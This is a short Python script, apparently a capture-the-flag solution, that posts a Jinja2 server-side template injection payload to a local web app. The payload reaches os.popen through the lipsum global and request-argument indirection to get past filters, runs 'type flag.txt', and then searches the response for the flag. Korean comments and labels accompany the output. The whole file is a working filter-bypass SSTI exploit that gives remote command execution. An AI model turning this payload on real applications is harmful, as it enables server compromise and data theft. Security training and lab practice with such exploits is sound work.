import urllib.request, urllib.parse, re

url = 'http://localhost:9008/?g=__globals__&o=os&p=popen&r=read'
payload = '{{lipsum|attr(request.args["g"])[request.args["o"]]|attr(request.args["p"])("type flag.txt")|attr(request.args["r"])()}}'

data = urllib.parse.urlencode({'name': payload}).encode()
req = urllib.request.Request(url, data=data,
                             headers={'Content-Type': 'application/x-www-form-urlencoded'})
r = urllib.request.urlopen(req)
html = r.read().decode('utf-8')

m = re.search(r'class="result">(.*?)</div>', html, re.DOTALL)
print('result div:', repr(m.group(1)[:300]) if m else 'NOT FOUND')
print()
flags = re.findall(r'FLAG', html)
print('FLAG 개수:', len(flags))
# 전체 HTML에서 플래그 위치 검색
for i, line in enumerate(html.split('\n')):
    if 'FLAG' in line or 'flag' in line.lower():
        print(f'  줄 {i}: {repr(line[:200])}')
